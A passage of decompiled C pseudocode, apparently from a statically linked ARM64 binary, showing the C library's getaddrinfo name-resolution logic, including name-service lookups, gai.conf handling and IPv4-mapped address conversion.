            goto LAB_0044aa20;
          }
          local_9f0 = uVar23;
          uStack_9f4 = uVar13;
          uStack_9f8 = uVar20;
          uStack_9fc = uVar21;
          if ((uVar46 >> 1 & 1) == 0) {
            plVar24 = (long *)0x0;
            local_b18 = (long *)0x0;
            bVar15 = false;
LAB_00449c50:
            local_a78 = plVar24;
            if (local_a80 == (ulong *******)0x0) {
              uVar46 = 0;
              iVar17 = 0;
            }
            else {
LAB_00449c58:
              puVar28 = (uint *)&local_ab0;
              uVar46 = 0;
              pppppppuVar40 = local_a80;
              do {
                uVar23 = *(uint *)(pppppppuVar40 + 2);
                if ((uVar23 & 0xffff) == 10) {
                  if (((((local_a68 & 0x100) == 0) || ((*param_3 & 0x18) != 8)) ||
                      (*(int *)((long)pppppppuVar40 + 0x14) != 0)) ||
                     ((*(int *)(pppppppuVar40 + 3) != 0 ||
                      (*(int *)((long)pppppppuVar40 + 0x1c) != -0x10000)))) {
                    uVar21 = 0x1c;
                    goto LAB_00449cc8;
                  }
                }
                else {
                  uVar21 = 0x10;
LAB_00449cc8:
                  if ((local_580 & (undefined1  [16])0x100000000) != (undefined1  [16])0x0) {
                    puVar33 = (uint *)local_580;
                    do {
                      while( true ) {
                        puVar25 = (uint *)FUN_00439ba0(uVar21 + 0x30);
                        *(uint **)puVar28 = puVar25;
                        if (puVar25 == (uint *)0x0) {
                          iVar17 = 10;
                          goto LAB_00449d90;
                        }
                        *puVar25 = *param_3;
                        puVar25[1] = uVar23 & 0xffff;
                        uVar22 = puVar33[1];
                        puVar25[2] = *puVar33;
                        puVar25[3] = uVar22;
                        puVar25[4] = uVar21;
                        *(uint **)(puVar25 + 6) = puVar25 + 0xc;
                        *(long **)(puVar25 + 8) = local_a78;
                        uVar22 = puVar33[2];
                        local_a78 = (long *)0x0;
                        puVar25[10] = 0;
                        puVar25[0xb] = 0;
                        *(short *)(puVar25 + 0xc) = (short)uVar23;
                        *(short *)((long)puVar25 + 0x32) = (short)uVar22;
                        if ((uVar23 & 0xffff) != 10) break;
                        puVar25[0xd] = 0;
                        puVar28 = puVar25 + 10;
                        uVar49 = *(undefined8 *)((long)pppppppuVar40 + 0x1c);
                        *(undefined8 *)(puVar25 + 0xe) = *(undefined8 *)((long)pppppppuVar40 + 0x14)
                        ;
                        *(undefined8 *)(puVar25 + 0x10) = uVar49;
                        puVar25[0x12] = *(uint *)((long)pppppppuVar40 + 0x24);
                        puVar25 = puVar33 + 7;
                        puVar33 = puVar33 + 4;
                        if ((*puVar25 & 1) == 0) goto LAB_00449d70;
                      }
                      puVar28 = puVar25 + 10;
                      puVar25[0xd] = *(uint *)((long)pppppppuVar40 + 0x14);
                      puVar25[0xe] = 0;
                      puVar25[0xf] = 0;
                      puVar25 = puVar33 + 7;
                      puVar33 = puVar33 + 4;
                    } while ((*puVar25 & 1) != 0);
                  }
LAB_00449d70:
                  uVar46 = uVar46 + 1;
                }
                pppppppuVar40 = (ulong *******)*pppppppuVar40;
              } while (pppppppuVar40 != (ulong *******)0x0);
              iVar17 = 0;
            }
            goto LAB_00449d90;
          }
          if ((uVar46 >> 7 & 1) != 0) {
            local_b18 = (long *)0x0;
            bVar15 = false;
            plVar31 = (long *)0x0;
            plVar24 = (long *)0x0;
LAB_0044a3b4:
            iVar17 = FUN_0047cc20(plVar31,&local_a60);
            if (iVar17 == 0) {
              FUN_0043a32c(plVar24);
              plVar24 = local_a60;
            }
            else {
              if (iVar17 != -0x69) {
                iVar17 = -iVar17;
                uVar46 = 0;
                goto LAB_00449d90;
              }
LAB_0044a3cc:
              if ((plVar24 == (long *)0x0) &&
                 (plVar24 = (long *)FUN_0043c580(param_1), plVar24 == (long *)0x0))
              goto LAB_0044aab0;
            }
            goto LAB_00449c50;
          }
          plVar24 = (long *)FUN_0043c580(0);
          if (plVar24 != (long *)0x0) {
            local_b18 = (long *)0x0;
            bVar15 = false;
            goto LAB_00449c50;
          }
          uVar46 = 0;
          iVar17 = 10;
LAB_00449d98:
          if ((local_a68 & 1) != 0) {
            FUN_0043a32c(local_a80);
          }
          FUN_0043a32c(local_a78);
          FUN_0043a32c(local_a70);
          if (local_990 != auStack_980) {
            FUN_0043a32c();
          }
          lVar47 = local_ab0;
          iVar11 = DAT_00534540;
          if (iVar17 == 0) {
            uVar23 = 0;
            lVar26 = local_ab0;
            if (local_ab0 == 0) {
              if (uVar46 < 2) {
                FUN_0047d700(local_aa8);
                goto LAB_00449b24;
              }
LAB_00449df4:
              FUN_004342a0(&DAT_00534540,FUN_00448ecc);
              local_580._8_8_ = 0x400;
              local_580._0_8_ = local_570;
              lVar26 = (long)(int)uVar23;
              uVar27 = FUN_0043bae0(local_580,lVar26,0x38);
              uVar29 = (ulong)uVar23;
              if ((uVar27 & 1) == 0) {
                FUN_0047d700(local_aa8);
                iVar17 = -10;
                goto LAB_00449ac0;
              }
              uVar49 = local_580._0_8_;
              plVar24 = (long *)(local_580._0_8_ + uVar29 * 6 * 8);
              if ((bVar39 & 1) == 0) {
                FUN_0047cf80(&local_aba,&local_ab9,&local_aa8,&local_aa0);
              }
              if (local_aa8 != (undefined2 *)0x0) {
                FUN_004653ec(local_aa8,local_aa0,0x18,FUN_00447e80);
              }
              lVar42 = 0;
              if (lVar47 != 0) {
                lVar8 = tpidr_el0;
                plVar31 = (long *)(uVar49 + 8);
                *(long *)uVar49 = lVar47;
                lVar42 = 0;
                lVar37 = 0;
                iVar18 = -1;
                *(int *)(uVar49 + 0x2c) = -1;
                *(long *)(uVar49 + uVar29 * 6 * 8) = 0;
                iVar17 = 0;
LAB_00449ed0:
                *(undefined1 *)((long)plVar31 + 0x1d) = 0;
                *(undefined2 *)((long)plVar31 + 0x1e) = 0;
                *(int *)(plVar31 + 4) = -1;
                if (iVar18 == -1) {
LAB_0044a3e0:
                  iVar17 = *(int *)(lVar47 + 4);
                  iVar18 = FUN_00446400(iVar17,0x80002,0);
                }
                else {
                  if ((iVar17 == 2) && (*(int *)(lVar47 + 4) == 10)) {
                    FUN_00443e60(iVar18);
                    goto LAB_0044a3e0;
                  }
                  local_a10 = ZEXT816(0);
                  FUN_00446180(iVar18,local_a10,0x10);
                }
                uVar45 = *(undefined8 *)(lVar47 + 0x18);
                bVar15 = *(int *)(lVar47 + 4) != 2;
                uVar20 = *(undefined4 *)(lVar47 + 0x10);
                local_a60 = (long *)CONCAT44(local_a60._4_4_,0x1c);
                if (iVar18 != -1) goto LAB_0044a378;
                if ((*(int *)(lVar8 + 0x50) == 0x61) && (!bVar15 && iVar17 == 10)) {
                  while( true ) {
                    iVar17 = 2;
                    iVar18 = FUN_00446400(2,0x80002,0);
                    if (iVar18 == -1) break;
LAB_0044a378:
                    iVar19 = FUN_00446180(iVar18,uVar45,uVar20);
                    if ((iVar19 == 0) &&
                       (iVar19 = FUN_004461c0(iVar18,plVar31,&local_a60), iVar19 == 0)) {
                      *(undefined1 *)((long)plVar31 + 0x1c) = 0x1c;
                      *(undefined1 *)((long)plVar31 + 0x1d) = 1;
                      bVar15 = *(int *)(lVar47 + 4) == 2;
                      if (local_aa8 == (undefined2 *)0x0) goto LAB_0044a438;
                      puVar41 = local_aa8;
                      if (!bVar15 || iVar17 != 2) {
                        local_a10._8_8_ = plVar31[1];
                        local_a00 = (uint)plVar31[2];
                        uStack_9fc = (uint)((ulong)plVar31[2] >> 0x20);
                        uVar27 = local_aa0;
                        goto joined_r0x0044a49c;
                      }
                      local_a10._8_8_ = 0;
                      local_a00 = 0xffff0000;
                      uStack_9fc = *(uint *)((long)plVar31 + 4);
                      uVar38 = local_aa0;
                      if ((uStack_9fc & 0xff) == 0x7f) {
                        uStack_9fc = 0x100007f;
                        if (local_aa0 != 0) goto LAB_0044a4b0;
                        iVar17 = 2;
                      }
                      else {
                        if (local_aa0 != 0) goto LAB_0044a4b0;
                        iVar17 = 2;
                      }
                      goto LAB_00449f74;
                    }
                    if ((*(int *)(lVar8 + 0x50) != 0x61) || (bVar15 || iVar17 != 10)) break;
                    FUN_00443e60(iVar18);
                  }
                }
                *(undefined1 *)((long)plVar31 + 0x1c) = 0;
                goto LAB_00449f74;
              }
LAB_0044a054:
              uStack_a54 = 0;
              local_a60 = (long *)uVar49;
              local_a58 = uVar23;
              if (DAT_0053452c == 0) {
                FUN_00464fe0(plVar24,lVar26,8,FUN_004485a0,&local_a60);
              }
              else {
                iVar17 = FUN_004b0730(0,1,&DAT_00534544);
                if (iVar17 != 0) {
                  FUN_00431100(&DAT_00534544);
                }
                if (((iVar11 != 0) && (DAT_00534528 != 0)) &&
                   ((iVar17 = FUN_00443b40("/etc/gai.conf",local_a10), iVar17 != 0 ||
                    ((local_9b8 != DAT_00534530 || (local_9b0 != DAT_00534538)))))) {
                  FUN_00448ecc();
                }
                FUN_00464fe0(plVar24,lVar26,8,FUN_004485a0,&local_a60);
                iVar17 = FUN_004b09a0(0,&DAT_00534544);
                if (1 < iVar17) {
                  FUN_00431204(&DAT_00534544);
                }
              }
              lVar47 = *(long *)(uVar49 + *(long *)(uVar49 + uVar29 * 6 * 8) * 6 * 8);
              lVar26 = lVar47;
              if (1 < (int)uVar23) {
                lVar37 = lVar47;
                plVar31 = plVar24 + 1;
                do {
                  plVar34 = plVar31 + 1;
                  lVar26 = *(long *)(uVar49 + *plVar31 * 6 * 8);
                  *(long *)(lVar37 + 0x28) = lVar26;
                  lVar37 = lVar26;
                  plVar31 = plVar34;
                } while (plVar34 != plVar24 + (ulong)(uVar23 - 2) + 2);
              }
              *(undefined8 *)(lVar26 + 0x28) = 0;
              *(long *)(lVar47 + 0x20) = lVar42;
              if ((undefined1 *)local_580._0_8_ == local_570) goto LAB_0044a538;
              FUN_0043a32c();
              FUN_0047d700(local_aa8);
            }
            else {
              do {
                lVar26 = *(long *)(lVar26 + 0x28);
                uVar23 = uVar23 + 1;
              } while (lVar26 != 0);
              if (1 < uVar46) goto LAB_00449df4;
LAB_0044a538:
              FUN_0047d700(local_aa8);
            }
            *param_4 = lVar47;
            iVar17 = 0;
            goto LAB_00449ac0;
          }
        }
        else {
          if ((uVar46 >> 6 & 1) == 0) {
            bVar15 = false;
            puVar28 = &uStack_9fc;
            uStack_9f8 = 0;
            uStack_9fc = 0;
            local_9f0 = 0;
            uStack_9f4 = 0;
            iVar17 = FUN_00446acc(param_1,puVar28);
            pppppppuVar40 = (ulong *******)local_a10;
            local_b18 = param_1;
            if (iVar17 != 0) goto LAB_00449c0c;
LAB_0044a5b8:
            lVar47 = FUN_0043c200(local_b18,0x25);
            if (lVar47 == 0) {
              iVar17 = FUN_0047dd40(10,local_b18,puVar28);
            }
            else {
              iVar17 = FUN_0047dea0(10,local_b18,lVar47 - (long)local_b18,puVar28);
            }
            if (0 < iVar17) {
              uVar46 = param_3[1];
              if (uVar46 != 0 && uVar46 != 10) {
                if ((((uVar46 == 2) && (*(int *)((long)pppppppuVar40 + 0x14) == 0)) &&
                    (puVar28[1] == 0)) && (puVar28[2] == 0xffff0000)) {
                  *(undefined4 *)((long)pppppppuVar40 + 0x14) = *(undefined4 *)(pppppppuVar40 + 4);
                  uVar20 = 2;
                  goto LAB_0044a998;
                }
                goto LAB_0044a63c;
              }
              uVar20 = 10;
LAB_0044a998:
              *(undefined4 *)(pppppppuVar40 + 2) = uVar20;
              if ((lVar47 != 0) &&
                 (iVar17 = FUN_0047ce60(puVar28,lVar47 + 1,
                                        (undefined1 *)((long)pppppppuVar40 + 0x24)), iVar17 != 0)) {
                local_a80 = (ulong *******)0x0;
                goto LAB_0044a91c;
              }
              uVar46 = *param_3;
              goto LAB_00449c24;
            }
            local_a80 = (ulong *******)0x0;
            if ((*param_3 >> 2 & 1) == 0) goto LAB_0044a750;
LAB_0044a91c:
            uVar46 = 0;
            iVar17 = 2;
LAB_00449d90:
            if (bVar15) {
LAB_0044a660:
              FUN_0043a32c(local_b18);
            }
            goto LAB_00449d98;
          }
          uStack_9fc = uVar21;
          local_9f0 = uVar23;
          iVar17 = FUN_0047cae0(param_1,&local_a60);
          plVar24 = local_a60;
          pppppppuVar40 = local_a80;
          if (iVar17 != 0) {
            if (local_990 != auStack_980) {
              FUN_0043a32c();
            }
            goto LAB_00449aa4;
          }
          local_b18 = local_a60;
          bVar15 = true;
          if (local_a80 == (ulong *******)0x0) {
            lVar47 = local_68 - *(long *)PTR_DAT_0051fb38;
            if (lVar47 == 0) {
              FUN_00460a80("at != NULL","getaddrinfo.c",0x373,"text_to_binary_address");
            }
            goto LAB_0044b4c0;
          }
          puVar28 = (uint *)((long)local_a80 + 0x14);
          puVar28[0] = 0;
          puVar28[1] = 0;
          *(undefined8 *)((long)pppppppuVar40 + 0x1c) = 0;
          iVar17 = FUN_00446acc(plVar24,puVar28);
          if (iVar17 == 0) goto LAB_0044a5b8;
LAB_00449c0c:
          if ((param_3[1] & 0xfffffffd) != 0) {
            if ((param_3[1] == 10) && (uVar46 = *param_3, (uVar46 >> 3 & 1) != 0)) {
              *(undefined4 *)(pppppppuVar40 + 4) = *(undefined4 *)((long)pppppppuVar40 + 0x14);
              pppppppuVar40[2] = (ulong ******)0xa;
              pppppppuVar40[3] = (ulong ******)0xffff000000000000;
              goto LAB_00449c24;
            }
LAB_0044a63c:
            uVar46 = 0;
            iVar17 = 9;
            local_a80 = (ulong *******)0x0;
            goto LAB_00449d90;
          }
          *(undefined4 *)(pppppppuVar40 + 2) = 2;
          uVar46 = *param_3;
LAB_00449c24:
          if ((uVar46 >> 1 & 1) != 0) {
            plVar24 = (long *)FUN_0043c580(local_b18);
            if (plVar24 != (long *)0x0) {
              local_a78 = plVar24;
              if (local_a80 != (ulong *******)0x0) {
                if (((*param_3 >> 1 & 1) != 0) &&
                   (plVar31 = local_a78, plVar24 = local_a78, (*param_3 >> 7 & 1) != 0))
                goto LAB_0044a3b4;
                goto LAB_00449c50;
              }
              goto LAB_0044a750;
            }
            local_a80 = (ulong *******)0x0;
LAB_0044aab0:
            uVar46 = 0;
            iVar17 = 10;
            goto LAB_00449d90;
          }
          if (local_a80 != (ulong *******)0x0) goto LAB_00449c58;
LAB_0044a750:
          if ((param_3[1] == 2) && ((*param_3 >> 1 & 1) == 0)) {
            lVar47 = tpidr_el0;
            do {
              iVar17 = FUN_0044b5e0(local_b18,2,&local_a60,local_990,uStack_988,&local_a98,
                                    (int *)(lVar47 + 0x70));
              if (iVar17 != 0x22) {
                if (iVar17 != 0) {
LAB_0044ae5c:
                  uVar46 = 0;
                  if (*(int *)(lVar47 + 0x70) == -1) goto LAB_0044b258;
                  iVar17 = 5;
                  if (*(int *)(lVar47 + 0x70) == 2) {
                    iVar17 = 3;
                  }
                  goto LAB_00449d90;
                }
                if (local_a98 == 0) {
                  uVar46 = 0;
                  iVar17 = 2;
                  if (*(int *)(lVar47 + 0x70) == 4) {
                    iVar17 = 5;
                  }
                  goto LAB_00449d90;
                }
                uVar29 = FUN_00447fac(param_3,2,local_a98,&local_a80);
                if ((uVar29 & 1) != 0) {
                  local_a68 = CONCAT71(local_a68._1_7_,1);
                  if (local_a80 == (ulong *******)0x0) goto LAB_0044a760;
                  goto LAB_0044ae30;
                }
                break;
              }
              if (*(int *)(lVar47 + 0x70) != -1) goto LAB_0044ae5c;
              uVar29 = FUN_00479ba0(&local_990);
            } while ((uVar29 & 1) != 0);
            goto LAB_0044aab0;
          }
LAB_0044a760:
          if (DAT_0053454c < 1) {
            local_a80 = (ulong *******)0x0;
            if (DAT_0053454c == 0) goto LAB_0044ac7c;
LAB_0044a784:
            uVar23 = 0xffffffff;
            local_ab8 = 0;
            local_ab4 = 0xffffffff;
            uVar21 = FUN_004823e0(5,&local_a98);
            uVar46 = uVar21 & 0xff;
            lVar47 = FUN_00481280();
            if (lVar47 == 0) {
              lVar26 = tpidr_el0;
              if (*(int *)(lVar26 + 0x50) != 0xc) goto LAB_0044b2b8;
LAB_0044b354:
              iVar17 = 10;
LAB_0044b2e8:
              if ((local_a68 & 1) != 0) {
                FUN_0043a32c(local_a80);
              }
              uVar46 = 0;
              FUN_0043a32c(local_a78);
              FUN_0043a32c(local_a70);
              local_a80 = (ulong *******)0x0;
              local_a78 = (long *)0x0;
              local_a70 = (long *)0x0;
              local_a68 = 0;
              goto LAB_00449d90;
            }
            lVar26 = tpidr_el0;
            if ((uVar21 & 1) == 0) {
LAB_0044b2b8:
              FUN_004814c0(lVar47);
              if (*(int *)(lVar26 + 0x70) == -1) goto LAB_0044b2e0;
            }
            else {
              uVar21 = 0;
              bVar16 = false;
              do {
                if ((local_a68 & 1) != 0) {
                  FUN_0043a32c(local_a80);
                }
                FUN_0043a32c(local_a78);
                FUN_0043a32c(local_a70);
                local_a80 = (ulong *******)0x0;
                local_a78 = (long *)0x0;
                local_a70 = (long *)0x0;
                local_a68 = 0;
                if (bVar16) {
                  lVar26 = tpidr_el0;
                  *(undefined4 *)(lVar26 + 0x70) = 0xffffffff;
                  *(undefined4 *)(lVar26 + 0x50) = 0x10;
                  break;
                }
                local_ab8 = 0;
                if ((param_3[1] == 0) &&
                   (pcVar30 = (code *)FUN_00482ae4(local_a98,"gethostbyname4_r"),
                   pcVar30 != (code *)0x0)) {
                  lVar26 = tpidr_el0;
                  while (uVar21 = (*pcVar30)(local_b18,&local_a80,local_990,uStack_988,
                                             (int *)(lVar26 + 0x50),(int *)(lVar26 + 0x70),0),
                        local_ab4 = uVar21, uVar21 != 1) {
                    local_a80 = (ulong *******)0x0;
                    iVar17 = *(int *)(lVar26 + 0x70);
                    if (((uVar21 != 0xfffffffe) || (*(int *)(lVar26 + 0x50) != 0x22)) ||
                       (iVar17 != -1)) {
                      if (iVar17 == 2) {
                        local_ab8 = 0xfffffffd;
                      }
                      else {
                        local_ab8 = (uint)(iVar17 == 4);
                      }
                      goto LAB_0044b3e8;
                    }
                    uVar29 = FUN_00479ba0(&local_990);
                    if ((uVar29 & 1) == 0) goto LAB_0044b000;
                  }
                  local_ab8 = uVar21;
                  if (((*param_3 >> 1 & 1) != 0) && (local_a78 == (long *)0x0)) {
                    plVar24 = (long *)FUN_0043c580(local_a80[1]);
                    if (plVar24 == (long *)0x0) {
LAB_0044b000:
                      FUN_004814c0(lVar47);
                      goto LAB_0044b354;
                    }
                    local_a78 = plVar24;
                  }
                  uVar22 = 0;
                  pppppppuVar40 = local_a80;
                  pppppppuVar35 = (ulong *******)&local_a80;
                  if (local_a80 != (ulong *******)0x0) {
                    do {
                      uVar4 = *(uint *)(pppppppuVar40 + 2);
                      pppppppuVar32 = (ulong *******)*pppppppuVar40;
                      uVar5 = param_3[1];
                      pppppppuVar36 = pppppppuVar40;
                      uVar12 = uVar46;
                      if (uVar4 == 2) {
                        if (uVar5 == 10) {
                          if ((*param_3 >> 3 & 1) == 0) goto LAB_0044b420;
                          *(undefined4 *)(pppppppuVar40 + 4) =
                               *(undefined4 *)((long)pppppppuVar40 + 0x14);
                          pppppppuVar40[2] = (ulong ******)0xa;
                          pppppppuVar40[3] = (ulong ******)0xffff000000000000;
                        }
                        else if ((uVar5 != 0) && (uVar5 != 2)) {
                          *pppppppuVar35 = (ulong ******)pppppppuVar32;
                          pppppppuVar36 = pppppppuVar35;
                          uVar12 = uVar22;
                        }
                      }
                      else if (uVar5 != 0) {
                        if (uVar4 == uVar5) {
                          if (uVar4 == 10) {
                            local_a68._0_2_ = CONCAT11(1,(undefined1)local_a68);
                          }
                        }
                        else {
LAB_0044b420:
                          *pppppppuVar35 = (ulong ******)pppppppuVar32;
                          pppppppuVar36 = pppppppuVar35;
                          uVar12 = uVar22;
                        }
                      }
                      uVar22 = uVar12;
                      pppppppuVar40 = pppppppuVar32;
                      pppppppuVar35 = pppppppuVar36;
                    } while (pppppppuVar32 != (ulong *******)0x0);
                    if ((uVar22 & 1) != 0) {
                      local_ab8 = 0;
                    }
                  }
LAB_0044b3e8:
                  uVar22 = (uVar21 + 2) * 2;
                  uVar21 = local_ab8;
                }
                else if ((((*param_3 >> 1 & 1) == 0) ||
                         (lVar26 = FUN_00482ae4(local_a98,"gethostbyname3_r"), lVar26 == 0)) &&
                        (lVar26 = FUN_00482ae4(local_a98,"gethostbyname2_r"), lVar26 == 0)) {
                  lVar26 = tpidr_el0;
                  local_ab4 = 0xffffffff;
                  *(undefined4 *)(lVar26 + 0x70) = 0xffffffff;
                  *(undefined4 *)(lVar26 + 0x50) = 0x10;
                  uVar22 = 2;
                }
                else {
                  uVar22 = param_3[1];
                  if (uVar22 == 0 || uVar22 == 10) {
                    iVar17 = FUN_00448184(lVar26,10,local_b18,param_3,&local_990,&local_a80);
                    if (iVar17 != 0) {
LAB_0044b4d8:
                      FUN_004814c0(lVar47);
                      goto LAB_0044b2e8;
                    }
                    uVar23 = local_ab4;
                    uVar21 = local_ab8;
                    if (((param_3[1] & 0xfffffffd) == 0) ||
                       (((param_3[1] == 10 && ((*param_3 >> 3 & 1) != 0)) &&
                        (((*param_3 >> 4 & 1) != 0 || ((local_a68 & 0x100) == 0))))))
                    goto LAB_0044b0c0;
                  }
                  else if ((uVar22 & 0xfffffffd) == 0) {
LAB_0044b0c0:
                    iVar17 = FUN_00448184(lVar26,2,local_b18,param_3,&local_990,&local_a80,
                                          &local_ab4,&local_ab8);
                    if (iVar17 != 0) goto LAB_0044b4d8;
                    if (param_3[1] == 2) {
                      uVar23 = local_ab4;
                      uVar21 = local_ab8;
                    }
                  }
                  plVar24 = local_a70;
                  if ((uVar23 == 1) || (local_ab4 == 1)) {
                    plVar31 = local_a78;
                    if (((*param_3 >> 1 & 1) != 0) && (local_a78 == (long *)0x0)) {
                      pcVar30 = (code *)FUN_00482ae4(local_a98,"getcanonname_r");
                      local_a60 = local_b18;
                      if (pcVar30 != (code *)0x0) {
                        lVar26 = tpidr_el0;
                        if (plVar24 == (long *)0x0) {
                          plVar24 = local_b18;
                        }
                        iVar17 = (*pcVar30)(plVar24,auStack_168,0x100,&local_a60,lVar26 + 0x50,
                                            lVar26 + 0x70);
                        if (iVar17 != 1) {
                          local_a60 = local_b18;
                        }
                      }
                      plVar31 = (long *)FUN_0043c580(local_a60);
                      if (plVar31 == (long *)0x0) goto LAB_0044b000;
                    }
                    local_a78 = plVar31;
                    local_ab4 = 1;
                    uVar22 = 6;
                  }
                  else if (uVar23 == 0xfffffffe) {
                    uVar22 = 0;
                    local_ab4 = uVar23;
                  }
                  else if (local_ab4 == 0xffffffff) {
                    uVar22 = 2;
                    if (uVar23 != 0xffffffff) {
                      uVar22 = (uVar23 + 2) * 2;
                      local_ab4 = uVar23;
                    }
                  }
                  else {
                    uVar22 = (local_ab4 + 2) * 2;
                  }
                }
                uVar22 = *(uint *)(local_a98 + 8) >> (ulong)(uVar22 & 0x1f) & 3;
                if (uVar22 == 1) break;
                bVar16 = uVar22 == 2;
                lVar26 = local_a98 + 0x10;
                plVar24 = (long *)(local_a98 + 0x10);
                local_a98 = lVar26;
              } while (*plVar24 != 0);
              FUN_004814c0(lVar47);
              if ((0xfffffffd < local_ab4) && (lVar47 = tpidr_el0, *(int *)(lVar47 + 0x70) == -1)) {
LAB_0044b2e0:
                iVar17 = 0xb;
                goto LAB_0044b2e8;
              }
              if (local_ab8 != 0 && uVar21 != 0) {
                iVar17 = 5;
                if (uVar21 == 0xfffffffd && local_ab8 == 0xfffffffd) {
                  iVar17 = 3;
                }
                goto LAB_0044b2e8;
              }
            }
            if (local_a80 == (ulong *******)0x0) goto LAB_0044a91c;
LAB_0044ae30:
            plVar24 = local_a78;
            if ((*param_3 >> 1 & 1) != 0) {
              if ((*param_3 >> 7 & 1) != 0) {
                plVar31 = local_a78;
                if (local_a78 == (long *)0x0) {
                  plVar31 = param_1;
                  plVar24 = (long *)0x0;
                }
                goto LAB_0044a3b4;
              }
              goto LAB_0044a3cc;
            }
            goto LAB_00449c50;
          }
          DAT_0053454c = DAT_0053454c + 1;
          if (DAT_0053454c < 0x65) {
            local_a80 = (ulong *******)0x0;
            goto LAB_0044a784;
          }
          DAT_0053454c = 0;
LAB_0044ac7c:
          local_a80 = (ulong *******)0x0;
          if ((DAT_00534975 & 1) != 0) goto LAB_0044a784;
          lVar47 = tpidr_el0;
          local_a60 = (long *)0x0;
          iVar17 = FUN_0044c700(local_b18,&local_a60,lVar47 + 0x70);
          plVar24 = local_a60;
          if (local_a60 == (long *)0x0) {
            if (iVar17 == 0) goto LAB_0044a91c;
            if (DAT_0053454c == 0) {
              if (*(int *)(lVar47 + 0x70) == -1) {
                if (*(int *)(lVar47 + 0x50) == 0xc) goto LAB_0044aab0;
              }
              else if (*(int *)(lVar47 + 0x70) == 2) {
                uVar46 = 0;
                iVar17 = 3;
                goto LAB_00449d90;
              }
LAB_0044b258:
              uVar46 = 0;
              iVar17 = 0xb;
              goto LAB_00449d90;
            }
LAB_0044af64:
            if (local_a80 == (ulong *******)0x0) goto LAB_0044a784;
            goto LAB_0044ae30;
          }
          lVar47 = *local_a60;
          puVar48 = (undefined4 *)local_a60[3];
          pppppppuVar40 = (ulong *******)FUN_0043ae4c((long)(int)lVar47,0x28);
          if (pppppppuVar40 == (ulong *******)0x0) {
LAB_0044b1f4:
            FUN_0043a32c(plVar24);
            iVar17 = 10;
          }
          else {
            local_a68 = CONCAT71(local_a68._1_7_,1);
            if ((int)lVar47 < 1) {
              plVar31 = local_a78;
              if ((((*param_3 >> 1 & 1) != 0) && (plVar24[1] != 0)) &&
                 (plVar31 = (long *)FUN_0043c580(), plVar24 = local_a60, plVar31 == (long *)0x0))
              goto LAB_0044b1f4;
            }
            else {
              lVar26 = plVar24[2];
              uVar29 = 0;
              lVar47 = 0;
              do {
                uVar46 = param_3[1];
                uVar23 = (uint)*(byte *)(lVar26 + lVar47);
                iVar17 = (int)uVar29;
                if (uVar23 == 2) {
                  if (uVar46 == 10) {
                    lVar42 = 4;
                    if ((*param_3 >> 3 & 1) != 0) {
                      lVar42 = 4;
                      pppppppuVar35 = pppppppuVar40 + uVar29 * 5;
                      *(undefined4 *)(pppppppuVar35 + 2) = 10;
                      uVar20 = *puVar48;
                      *(undefined4 *)((long)pppppppuVar35 + 0x1c) = 0xffff0000;
                      *(undefined4 *)(pppppppuVar35 + 4) = uVar20;
                      goto LAB_0044ad60;
                    }
                  }
                  else {
                    lVar42 = 4;
                    if ((uVar46 & 0xfffffffd) == 0) goto LAB_0044ad18;
                  }
                }
                else {
                  lVar42 = 0x10;
                  if (uVar46 == 0 || uVar23 == uVar46) {
LAB_0044ad18:
                    pppppppuVar35 = pppppppuVar40 + uVar29 * 5;
                    if (uVar46 == 0 || uVar23 == uVar46) {
                      *(uint *)(pppppppuVar35 + 2) = uVar23;
                      thunk_FUN_00400290((undefined1 *)((long)pppppppuVar35 + 0x14),puVar48,lVar42);
                      lVar26 = plVar24[2];
                      if (*(char *)(lVar26 + lVar47) == '\n') {
                        local_a68._0_2_ = CONCAT11(1,(undefined1)local_a68);
                      }
                    }
LAB_0044ad60:
                    uVar29 = (ulong)(iVar17 + 1);
                    *pppppppuVar35 =
                         (ulong ******)(pppppppuVar40 + ((long)iVar17 + 1U & 0xffffffff) * 5);
                  }
                }
                lVar47 = lVar47 + 1;
                puVar48 = (undefined4 *)((long)puVar48 + lVar42);
              } while ((int)lVar47 < (int)*plVar24);
              plVar31 = local_a78;
              if ((((*param_3 >> 1 & 1) != 0) && (plVar24[1] != 0)) &&
                 (plVar31 = (long *)FUN_0043c580(), plVar24 = local_a60, plVar31 == (long *)0x0))
              goto LAB_0044b1f4;
              local_a78 = plVar31;
              plVar31 = local_a78;
              if ((int)uVar29 != 0) {
                pppppppuVar40[((long)(int)uVar29 - 1U & 0xffffffff) * 5] = (ulong ******)0x0;
                local_a80 = pppppppuVar40;
                FUN_0043a32c(plVar24);
                goto LAB_0044af64;
              }
            }
            local_a78 = plVar31;
            FUN_0043a32c(plVar24);
            iVar17 = 2;
          }
          FUN_0043a32c(pppppppuVar40);
          local_a68 = local_a68 & 0xffffffffffffff00;
          if (bVar15) {
            uVar46 = 0;
            goto LAB_0044a660;
          }
          FUN_0043a32c(local_a78);
          FUN_0043a32c(local_a70);
          if (local_990 != auStack_980) {
            FUN_0043a32c();
          }
        }
        iVar17 = -iVar17;
        lVar47 = local_ab0;
        while (lVar47 != 0) {
          lVar26 = *(long *)(lVar47 + 0x28);
          FUN_0043a32c(*(undefined8 *)(lVar47 + 0x20));
          FUN_0043a32c(lVar47);
          lVar47 = lVar26;
        }
      }
      else {
        local_a90 = param_2;
        local_a88 = FUN_0046d5c0(param_2,&local_a60,10);
        if ((char)*local_a60 != '\0') {
          if ((*param_3 >> 10 & 1) != 0) {
            FUN_0047d700(local_aa8);
            goto LAB_00449b24;
          }
          local_a88 = 0xffffffff;
        }
        local_580._0_12_ = ZEXT812(0);
        local_580._12_4_ = 0;
        local_990 = auStack_980;
        uStack_988 = 0x400;
        local_570 = local_580;
        auStack_560 = local_580;
        local_550 = local_580;
        local_540 = local_580;
        local_530 = local_580;
        auStack_520 = local_580;
        local_510 = local_580;
        local_500 = local_580;
        local_4f0 = local_580;
        uVar46 = param_3[2];
        uVar23 = param_3[3];
        if (uVar23 == 0 && uVar46 == 0) {
          if (-1 < (int)local_a88) {
            puVar33 = &DAT_004e1de8;
            uVar23 = 0;
            uVar46 = local_a88;
LAB_00449b60:
            uVar46 = ((uVar46 & 0xff00ff00) >> 8 | (uVar46 & 0xff00ff) << 8) & 0xffff;
LAB_00449b6c:
            uStack_988 = 0x400;
            local_570 = local_4f0;
            auStack_560 = local_4f0;
            local_550 = local_4f0;
            local_540 = local_4f0;
            local_530 = local_4f0;
            auStack_520 = local_4f0;
            local_510 = local_4f0;
            local_500 = local_4f0;
            if (*(long *)(param_3 + 2) == 0) {
              puVar28 = puVar33 + 5;
              local_580 = local_4f0;
